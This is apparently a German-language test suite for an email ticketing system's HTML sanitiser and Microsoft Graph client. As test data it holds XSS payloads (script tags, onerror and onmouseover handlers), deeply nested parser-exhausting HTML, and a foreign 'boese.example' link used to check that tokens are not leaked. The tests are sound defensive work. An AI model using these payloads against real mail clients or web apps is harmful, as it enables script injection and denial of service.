    expect(sanitizeEmailHtml('<table><tr><td colspan="2" rowspan="3">a</td><td colspan="999999999">b</td><th rowspan="2 onmouseover=alert(1)">c</th><td colspan="-1">d</td></tr></table>')).toBe(
      '<table><tr><td colspan="2" rowspan="3">a</td><td>b</td><th>c</th><td>d</td></tr></table>',
    );
  });
  it("verarbeitet übertief verschachteltes HTML nicht als HTML – der Parser bräuchte dafür quadratische Zeit", () => {
    // Gewöhnliche Tiefe (auch lange Antwortketten): unverändert als HTML.
    const normal = `${"<blockquote><div>".repeat(150)}<p>innen</p>${"</div></blockquote>".repeat(150)}`;
    expect(exceedsNestingDepth(normal)).toBe(false);
    expect(sanitizeEmailHtml(normal)).toContain("<blockquote><div><blockquote>");
    // Viele Elemente nebeneinander sind keine Tiefe.
    expect(exceedsNestingDepth("<p>x</p><br><img src=x>".repeat(20_000))).toBe(false);
    expect(exceedsNestingDepth(`${"<div>".repeat(MAX_HTML_NESTING_DEPTH)}x`)).toBe(false);
    expect(exceedsNestingDepth(`${"<div>".repeat(MAX_HTML_NESTING_DEPTH + 1)}x`)).toBe(true);
    // Getarnte Tiefe: nie geschlossene Elemente, unpassende schließende Tags, implizit geschlossene Absätze.
    expect(exceedsNestingDepth("<b>".repeat(5000))).toBe(true);
    expect(exceedsNestingDepth("<div></zzz>".repeat(5000))).toBe(true);
    expect(exceedsNestingDepth("<p><div></p>".repeat(5000))).toBe(true);
    expect(exceedsNestingDepth("<p>".repeat(5000))).toBe(false); // <p> schließt den vorherigen Absatz

    // 300.000 ineinander geschachtelte Elemente (gut 1,5 MB) würden den Parser eine halbe Minute beschäftigen.
    const hostile = `${"<div>".repeat(300_000)}Text <b>bleibt</b> &amp; lesbar<script>alert(1)</script>${"</div>".repeat(300_000)}`;
    const started = performance.now();
    const clean = sanitizeEmailHtml(hostile);
    const rendered = renderMailBody({ html: hostile, text: null });
    const text = htmlToText(hostile);
    expect(performance.now() - started).toBeLessThan(3000);
    expect(clean).toBe("<p>Text bleibt &amp; lesbar alert(1)</p>");
    expect(rendered).toContain("Die Formatierung dieser E-Mail wurde entfernt");
    expect(text).toBe("Text bleibt & lesbar alert(1)");
    expect(sanitizeRichText(`${"<i>".repeat(50_000)}x`)).toBe("<p>x</p>");
  });
  it("begrenzt den Rohinhalt vor der Bereinigung und entfernt eingebettete Dateien", () => {
    // In den Text eingebettete Dateien (data:-Adressen) zählen nicht zur Länge und werden nie übernommen.
    const embedded = `<p>Vorher</p><img alt="Diagramm" src="data:image/png;base64,${"QUJD".repeat(700_000)}"><p>Nachher</p>`;
    expect(embedded.length).toBeGreaterThan(MAX_RAW_BODY_CHARS);
    expect(renderMailBody({ html: embedded, text: null })).toBe("<p>Vorher</p><span>[Bild: Diagramm]</span><p>Nachher</p>");

    const long = `<p>ANFANG</p>${"<p>Zeile mit etwas Text.</p>".repeat(100_000)}<p>ENDE</p><p title="abgeschn`;
    const html = renderMailBody({ html: long, text: null });
    expect(html.startsWith("<p>ANFANG</p>")).toBe(true);
    expect(html).not.toContain("ENDE");
    expect(html.endsWith("<p><em>Die E-Mail ist ungewöhnlich lang und wurde gekürzt. Die vollständige Nachricht liegt im Postfach.</em></p>")).toBe(true);
    expect(html.length).toBeLessThan(MAX_RAW_BODY_CHARS + 500);
    expect(sanitizeRichText(html)).toBe(html);

    const text = renderMailBody({ html: null, text: `Anfang\n\n${"Zeile\n".repeat(400_000)}ENDE` });
    expect(text).not.toContain("ENDE");
    expect(text).toContain("wurde gekürzt");
  });
  it("macht abgeschnittene Zeichenpaare (unpaarige Surrogate) speicherbar", () => {
    // PostgreSQL lehnt sie in JSON-Spalten ab – betroffen wären Empfängerlisten, Kopfzeilen und das Protokoll.
    const lone = "\ud83d";
    const isWellFormed = (value: unknown) => !/[\ud800-\udbff](?![\udc00-\udfff])|(?<![\ud800-\udbff])[\udc00-\udfff]/.test(JSON.stringify(value));
    expect(stripControlChars(`a${lone}b😀c\udc00`)).toBe("a\ufffdb😀c\ufffd");
    expect(sanitizeEmailHtml(`<p>Gruß ${lone}</p>`)).toBe("<p>Gruß \ufffd</p>");
    expect(cleanSubject(`Betreff ${lone}`)).toBe("Betreff \ufffd");
    // Auch das Kürzen selbst darf kein Zeichenpaar trennen.
    expect(isWellFormed(cleanSubject(`${"x".repeat(499)}😀`))).toBe(true);
    expect(isWellFormed(fromGraphRecipient({ emailAddress: { address: "anna@alpha.example", name: `${"n".repeat(199)}😀` } }))).toBe(true);
    expect(fromGraphRecipient({ emailAddress: { address: "anna@alpha.example", name: `Anna ${lone}` } })).toEqual({ address: "anna@alpha.example", name: "Anna \ufffd" });
    expect(isWellFormed(splitDisplayName(`${"v".repeat(99)}😀 Nachname${lone}`, "x@y.de"))).toBe(true);
    expect(isWellFormed(summarizeHeaders(buildHeaderMap([{ name: "List-Id", value: `${"l".repeat(999)}😀` }, { name: "Precedence", value: `bulk${lone}` }])))).toBe(true);
    expect(normalizeAddress(`an${lone}na@alpha.example`)).toBeNull();
    expect(normalizeAddress("änna😀@alpha.example")).toBe("änna😀@alpha.example");
  });
});

describe("Signatur", () => {
  it("setzt Platzhalter HTML-maskiert ein", () => {
    const signature = '<p>Viele Grüße<br>{{agent.name}} · {{ agent.email }}</p><p><a href="mailto:{{agent.email}}">E-Mail</a> {{unbekannt}} {{agent.password}}</p>';
    const rendered = renderSignature(signature, { name: 'Max <img src=x onerror=alert(1)> "Mustermann" & Co', email: `o'brien"><script>@x.de` });
    expect(rendered).toContain('Max &lt;img src=x onerror=alert(1)&gt; "Mustermann" &amp; Co');
    expect(rendered).not.toMatch(/<img|<script|onerror=alert\(1\)>/);
    expect(rendered).toContain("{{unbekannt}} {{agent.password}}");
    expect(rendered).toContain(`<a href="mailto:o'brien&quot;&gt;&lt;script&gt;@x.de" rel=`);
    expect(renderSignature(null, { name: "A", email: "a@x.de" })).toBe("");
    // Bilder funktionieren in der versendeten Signatur nicht (interne Adresse) und werden durch ihren Alternativtext ersetzt.
    expect(renderSignature('<p>xperteer <img src="/api/v1/attachments/logo-1?inline=1" alt="Logo"><img src="https://x.example/pixel.gif"></p>', { name: "A", email: "a@x.de" })).toBe("<p>xperteer <span>[Bild: Logo]</span></p>");
    expect(renderSignature("<p>{{agent.name}}</p>", { name: "{{agent.email}}", email: "geheim@x.de" })).toBe("<p>{{agent.email}}</p>"); // keine zweite Ersetzungsrunde
  });
});

describe("Graph-Nachrichten einlesen", () => {
  const message = (overrides: Partial<GraphMessage>): GraphMessage => ({
    id: "AAkALg-1",
    internetMessageId: "<abc@alpha.example>",
    conversationId: "conv",
    subject: " AW:\tBetreff\u0000 ",
    from: { emailAddress: { address: "Anna@Alpha.example", name: "Anna Albrecht" } },
    sender: null,
    toRecipients: [{ emailAddress: { address: "support@x.de" } }, { emailAddress: { address: "kaputt" } }],
    ccRecipients: [],
    replyTo: [{ emailAddress: { address: "Antwort@Alpha.example" } }],
    receivedDateTime: "2026-10-13T08:00:00Z",
    sentDateTime: null,
    hasAttachments: false,
    isDraft: false,
    isRead: false,
    body: { contentType: "html", content: "<p>Hallo</p>" },
    uniqueBody: null,
    internetMessageHeaders: [{ name: "In-Reply-To", value: "<vor@x.de>" }, { name: "References", value: "<erste@x.de> <vor@x.de>" }],
    parentFolderId: null,
    bodyOmitted: false,
    ...overrides,
  });
  it("normalisiert Absender, Empfänger, Verweise und Inhalt", () => {
    const mail = parseGraphMessage(message({}), new Date(0));
    expect(mail).toMatchObject({ graphId: "AAkALg-1", internetMessageId: "<abc@alpha.example>", inReplyTo: "<vor@x.de>", references: ["<erste@x.de>", "<vor@x.de>"], subject: "AW: Betreff", from: { address: "anna@alpha.example", name: "Anna Albrecht" }, to: [{ address: "support@x.de", name: null }], replyTo: { address: "antwort@alpha.example", name: null } });
    expect(mail.receivedAt.toISOString()).toBe("2026-10-13T08:00:00.000Z");
    expect(mail.body).toEqual({ html: "<p>Hallo</p>", text: null });
    const text = parseGraphMessage(message({ body: { contentType: "Text", content: "nur Text" }, internetMessageId: null, internetMessageHeaders: [{ name: "Message-ID", value: "<aus-kopfzeile@x.de>" }], from: null, sender: { emailAddress: { address: "sender@x.de" } }, receivedDateTime: "kaputt" }), new Date(5));
    expect(text).toMatchObject({ internetMessageId: "<aus-kopfzeile@x.de>", inReplyTo: null, references: [], from: { address: "sender@x.de" }, body: { html: null, text: "nur Text" } });
    expect(text.receivedAt.getTime()).toBe(5);
  });
  it("liest Rollen aus dem Zugriffstoken und kennzeichnet vorübergehende Fehler", () => {
    const token = `x.${Buffer.from(JSON.stringify({ roles: ["Mail.Send", 5] })).toString("base64url")}.y`;
    expect(tokenRoles(token)).toEqual(["Mail.Send"]);
    expect(tokenRoles(`x.${Buffer.from("{}").toString("base64url")}.y`)).toEqual([]);
    expect(tokenRoles("kein-jwt")).toBeNull();
    expect(new GraphError("throttled", "x", { operation: "o" }).transient).toBe(true);
    expect(new GraphError("network", "x", { operation: "o" }).transient).toBe(true);
    expect(new GraphError("forbidden", "x", { operation: "o", status: 403 }).transient).toBe(false);
  });
});

describe("Bereits gespeicherte Nachrichten erkennen", () => {
  const at = new Date("2026-10-13T08:00:00Z");
  const item = { graphId: "neu", fromAddress: "anna@alpha.example", receivedAt: at };
  const row = (overrides: object) => ({ graphId: "alt", direction: "INBOUND" as const, fromAddress: "anna@alpha.example", receivedAt: at, ...overrides });

  it("dieselbe Graph-ID oder dieselbe Nachricht unter neuer ID: bekannt", () => {
    expect(isAlreadyStored([], item)).toBe(false);
    expect(isAlreadyStored([row({ graphId: "neu", fromAddress: "x@y.de", receivedAt: null })], item)).toBe(true);
    // Eigene gesendete E-Mail (Postfach als Empfänger): Die Message-ID gehört der ausgehenden Nachricht.
    expect(isAlreadyStored([row({ direction: "OUTBOUND", fromAddress: "support@x.de", receivedAt: null })], item)).toBe(true);
    // Kopie oder Wiederimport im Postfach: gleicher Absender, gleiche Eingangszeit.
    expect(isAlreadyStored([row({})], item)).toBe(true);
  });
  it("mehrfach vergebene Message-ID eines anderen Absenders oder Zeitpunkts: neue Nachricht", () => {
    expect(isAlreadyStored([row({ receivedAt: new Date(at.getTime() + 60_000) })], item)).toBe(false);
    expect(isAlreadyStored([row({ fromAddress: "formular@alpha.example" })], item)).toBe(false);
    expect(isAlreadyStored([row({ receivedAt: null })], item)).toBe(false);
    expect(isAlreadyStored([row({ fromAddress: "" })], { ...item, fromAddress: null })).toBe(true);
  });
});

describe("Graph-Client: Wiederholungen", () => {
  const config = { mailbox: "support@x.example", tenantId: "t", clientId: "c", clientSecret: "geheim", graphBaseUrl: "https://graph.test/v1.0", loginBaseUrl: "https://login.test" };
  const client = (graphFetch: () => Promise<Response>) => {
    const calls = { graph: 0 };
    const fetchImpl = (async (input: RequestInfo | URL) => {
      if (String(input).startsWith("https://login.test/")) return Response.json({ access_token: "x.e30.y", expires_in: 3600 });
      calls.graph++;
      return graphFetch();
    }) as typeof fetch;
    resetGraphTokenCache();
    setGraphSleep(async () => undefined);
    return { api: new GraphMailClient(config, fetchImpl), calls };
  };

  it("wiederholt Netzwerkfehler lesender Aufrufe, aber nicht nach einer Zeitüberschreitung", async () => {
    const refused = client(() => Promise.reject(Object.assign(new TypeError("fetch failed"), { cause: { code: "ECONNREFUSED" } })));
    await expect(refused.api.getFolder("inbox")).rejects.toMatchObject({ kind: "network", message: "Microsoft Graph ist nicht erreichbar (ECONNREFUSED)." });
    expect(refused.calls.graph).toBe(4);

    // Jeder weitere Versuch würde wieder bis zum Zeitlimit warten und den Worker blockieren.
    const timeout = client(() => Promise.reject(new DOMException("The operation was aborted due to timeout", "TimeoutError")));
    await expect(timeout.api.getFolder("inbox")).rejects.toMatchObject({ kind: "network", message: "Microsoft Graph ist nicht erreichbar (Zeitüberschreitung)." });
    expect(timeout.calls.graph).toBe(1);
    setGraphSleep(undefined);
  });
  it("wiederholt schreibende Aufrufe nach unklarem Ausgang nicht und sendet das Token nur an Graph", async () => {
    const dropped = client(() => Promise.reject(new TypeError("fetch failed")));
    await expect(dropped.api.sendDraft("AAkALg-1")).rejects.toMatchObject({ kind: "network" });
    expect(dropped.calls.graph).toBe(1);
    // Eine Fortsetzungsadresse auf fremdem Host wird nicht aufgerufen.
    const foreign = client(() => Promise.resolve(Response.json({ value: [] })));
    await expect(foreign.api.deltaInboxPage("https://boese.example/v1.0/delta?$skiptoken=x", new Date())).rejects.toMatchObject({ kind: "sync_reset" });
    expect(foreign.calls.graph).toBe(0);
    setGraphSleep(undefined);
  });
});

describe("Graph-Client: Grenzen und Wiederholungsregeln", () => {
  const config = { mailbox: "support@x.example", tenantId: "t", clientId: "c", clientSecret: "geheim", graphBaseUrl: "https://graph.test/v1.0", loginBaseUrl: "https://login.test" };
  type Call = { method: string; url: string; headers: Headers };
  const client = (respond: (call: Call, index: number) => Response | Promise<Response>) => {
    const calls: Call[] = [];
    const fetchImpl = (async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (url.startsWith("https://login.test/")) return Response.json({ access_token: "x.e30.y", expires_in: 3600 });
      const call = { method: init?.method ?? "GET", url, headers: new Headers(init?.headers) };
      calls.push(call);
      return respond(call, calls.length - 1);
    }) as typeof fetch;
    resetGraphTokenCache();
    setGraphSleep(async () => undefined);
    return { api: new GraphMailClient(config, fetchImpl), calls };
  };
  const graphError = (status: number, code: string, headers: Record<string, string> = {}) => Response.json({ error: { code, message: code } }, { status, headers });

  it("ruft eine übergroße Nachricht ohne Inhalt ab, statt sie unbegrenzt in den Speicher zu lesen", async () => {
    const megabyte = new Uint8Array(1024 * 1024).fill(0x20);
    let delivered = 0;
    const { api, calls } = client((call) => {
      if (call.url.includes("body,uniqueBody")) {
        // 40 MB „Inhalt“ – gelesen werden höchstens gut 30 MB, dann bricht der Client ab.
        const stream = new ReadableStream<Uint8Array>({
          pull(controller) {
            if (delivered++ < 40) controller.enqueue(megabyte);
            else controller.close();
          },
        });
        return new Response(stream, { headers: { "content-type": "application/json" } });
      }
      return Response.json({ id: "AAkALg-1", subject: "Riesig", from: { emailAddress: { address: "anna@alpha.example" } }, internetMessageHeaders: [{ name: "Message-ID", value: "<gross@x.de>" }], receivedDateTime: "2026-10-13T08:00:00Z" });
    });
    const message = await api.getMessage("AAkALg-1");
    expect(delivered).toBeLessThan(35);
    expect(calls).toHaveLength(2);
    expect(calls[1]!.url).not.toMatch(/body/i);
    expect(message).toMatchObject({ id: "AAkALg-1", bodyOmitted: true, body: null, uniqueBody: null, subject: "Riesig" });
    const mail = parseGraphMessage(message, new Date(0));
    expect(mail).toMatchObject({ internetMessageId: "<gross@x.de>", body: { html: null, text: BODY_OMITTED_TEXT }, uniqueBody: null });
    expect(renderMailBody(mail.body)).toContain("ungewöhnlich groß und wurde nicht übernommen");
    setGraphSleep(undefined);
  }, 30_000);

  it("wartet beim Senden nur eine Drosselung ab – ein 503 schließt nicht aus, dass die Nachricht bereits angenommen wurde", async () => {
    const unavailable = client(() => graphError(503, "ServiceUnavailable", { "retry-after": "1" }));
    await expect(unavailable.api.sendDraft("AAkALg-1")).rejects.toMatchObject({ kind: "unavailable", transient: true });
    expect(unavailable.calls).toHaveLength(1);

    const throttled = client((_call, index) => (index === 0 ? graphError(429, "TooManyRequests", { "retry-after": "1" }) : new Response(null, { status: 202 })));
    await expect(throttled.api.sendDraft("AAkALg-1")).resolves.toBeUndefined();
    expect(throttled.calls).toHaveLength(2);
    expect(throttled.calls.every((c) => c.method === "POST" && c.url.endsWith("/messages/AAkALg-1/send") && c.headers.get("prefer") === 'IdType="ImmutableId"')).toBe(true);

    // Entwürfe und Anhänge anlegen: 503 heißt laut Microsoft „später wiederholen“ – das geschieht innerhalb des Aufrufs.
    const draft = client((_call, index) => (index === 0 ? graphError(503, "ServiceUnavailable") : Response.json({ id: "AAkALg-neu" }, { status: 201 })));
    await expect(draft.api.createReplyDraft("AAkALg-1")).resolves.toEqual({ id: "AAkALg-neu" });
    expect(draft.calls).toHaveLength(2);
    setGraphSleep(undefined);
  });

  it("folgt Fortsetzungsadressen einer Anhangsliste nur begrenzt oft", async () => {
    const { api, calls } = client(() => Response.json({ value: [], "@odata.nextLink": "https://graph.test/v1.0/users/x/messages/y/attachments?$skip=1" }));
    await expect(api.listAttachments("AAkALg-1")).resolves.toEqual([]);
    expect(calls).toHaveLength(20);
    setGraphSleep(undefined);
  });

  it("hängt Dateien knapp über 3 MB direkt an, wenn Graph die Upload-Sitzung ablehnt – gleich mit welchem Fehlercode", async () => {
    const { api, calls } = client((call) => (call.url.endsWith("/createUploadSession") ? graphError(400, "ErrorInvalidRequest") : Response.json({ id: "att" }, { status: 201 })));
    await api.addAttachment("AAkALg-1", { name: "grenzfall.bin", contentType: "application/octet-stream", data: Buffer.alloc(3_050_000) });
    expect(calls.map((c) => c.url.split("/attachments")[1])).toEqual(["/createUploadSession", ""]);
    // Ab 3 MiB gibt es keinen direkten Weg mehr: Der Fehler der Upload-Sitzung zählt.
    const big = client(() => graphError(400, "ErrorInvalidRequest"));
    await expect(big.api.addAttachment("AAkALg-1", { name: "gross.bin", contentType: "application/octet-stream", data: Buffer.alloc(3 * 1024 * 1024) })).rejects.toMatchObject({ kind: "rejected" });
    expect(big.calls).toHaveLength(1);
    setGraphSleep(undefined);
  });

  it("sendet den Inhalt einer Upload-Sitzung ohne Zugriffstoken an die vorab autorisierte Adresse", async () => {
    const { api, calls } = client((call) => {
      if (call.url.endsWith("/createUploadSession")) return Response.json({ uploadUrl: "https://outlook.office.test/upload/sitzung?authtoken=vorab", expirationDateTime: "2026-10-13T09:00:00Z", nextExpectedRanges: ["0-"] }, { status: 201 });
      return call.headers.get("content-range")?.endsWith("-3999999/4000000") ? new Response(null, { status: 201 }) : Response.json({ nextExpectedRanges: ["3145728"] });
    });
    await api.addAttachment("AAkALg-1", { name: "hotfix.bin", contentType: "application/octet-stream", data: Buffer.alloc(4_000_000) });
    const puts = calls.filter((c) => c.method === "PUT");
    expect(puts.map((c) => c.headers.get("content-range"))).toEqual(["bytes 0-3145727/4000000", "bytes 3145728-3999999/4000000"]);
    expect(puts.every((c) => c.url.startsWith("https://outlook.office.test/") && c.headers.get("authorization") === null && c.headers.get("content-type") === "application/octet-stream")).toBe(true);
    // Eine unverschlüsselte Upload-Adresse wird nicht verwendet.
    const insecure = client(() => Response.json({ uploadUrl: "http://outlook.office.test/upload/x" }, { status: 201 }));
    await expect(insecure.api.addAttachment("AAkALg-1", { name: "a.bin", contentType: "application/octet-stream", data: Buffer.alloc(4_000_000) })).rejects.toMatchObject({ kind: "unexpected" });
    expect(insecure.calls.filter((c) => c.method === "PUT")).toHaveLength(0);
    setGraphSleep(undefined);
  });
});

describe("Benachrichtigungen", () => {
  it("haben deutsche Bezeichnungen und ein Ziel in der Oberfläche", () => {
    expect(NOTIFICATION_TYPE_LABEL.MAIL_UNASSIGNED).toBe("E-Mail ohne Kundenzuordnung");
    expect(Object.values(NOTIFICATION_TYPE_LABEL).every((label) => label.length > 3)).toBe(true);
    expect(notificationTarget({ ticketNumber: 1042, mailMessageId: null })).toEqual({ kind: "ticket", ticketNumber: 1042 });
    expect(notificationTarget({ ticketNumber: null, mailMessageId: "m1" })).toEqual({ kind: "mail", mailMessageId: "m1" });
    expect(notificationTarget({ ticketNumber: null })).toBeNull();
  });
});
